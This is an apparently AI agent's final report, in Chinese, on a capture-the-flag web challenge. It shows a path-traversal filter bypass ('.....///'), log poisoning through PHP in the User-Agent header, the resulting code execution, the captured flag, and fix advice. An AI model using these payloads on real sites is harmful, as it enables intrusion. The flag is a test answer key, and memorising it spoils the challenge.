# Action Call Record

## Action

- Name: directly_answer
- Human Readable Thought: 

## Params

```json
{"@action":"directly_answer","answer_payload":"## 结果\n\n**Flag：`flag{1939e32c-72e2-4691-8272-cbe431165ad0}`**\n\n## 漏洞与绕过\n\n入口 `GET /post.php?id=`，`post.php` 的防护为单次字符串替换后再拼接固定前缀：\n\n```php\n$post_id = $_GET['id'];\n$post_id = str_replace(['../', './', '..\\\\', '.\\\\'], '', $post_id);\n$file_to_include = \"posts/\" . $post_id;\nif (file_exists($file_to_include)) { include($file_to_include); }\n```\n\n`str_replace` 只做一遍替换，`.....///` 会在替换后重新组合出 `../`，重复 4 次即归一为 `../../../../`，从 `posts/` 逃逸到容器根：\n\n```\nGET /post.php?id=.....///.....///.....///.....///FLAG.php HTTP/1.1\n```\n\n对照结果：普通非法 id 返回 200 / 5326 字节 `Post not found.` 页面；上述载荷返回 200 / Content-Length: 0，说明已命中 `/FLAG.php` 并执行。该文件内容为 `\u003c?php flag{...} ?\u003e`（存在语法错误，直接包含不产生输出），因此改用二次通道取回源码。\n\n## 取回 flag（LFI → RCE）\n\n1. 以 `User-Agent: \u003c?php echo 'XFLAGX:'.file_get_contents('/FLAG.php'); ?\u003e` 请求 `/index.php`，向 `/var/log/apache2/access.log` 写入 PHP 代码。\n2. 包含日志文件：\n\n```\nGET /post.php?id=.....///.....///.....///.....///var/log/apache2/access.log HTTP/1.1\n```\n\n响应 200 / 26668 字节，命中执行结果：\n\n```\nXFLAGX:\u003c?php flag{1939e32c-72e2-4691-8272-cbe431165ad0} ?\u003e\n```\n\n## 风险落档\n\n| 项 | 内容 |\n|---|---|\n| 风险类型 | path-traversal（LFI 过滤绕过并升级为 RCE） |\n| 严重级别 | critical |\n| 风险库 hash | `93b157103ee9e524971549ed4448fd6e` |\n| 修复建议 | 弃用字符串替换，改为白名单比对或 `realpath` 前缀包含校验，禁止 include 用户可控路径；修正 `/FLAG.php` 语法 |\n\n另附等价载荷 `id=...././/...././/...././/...././/FLAG.php`，同样归一为 `../../../../`。","identifier":"final_flag_report"}
```

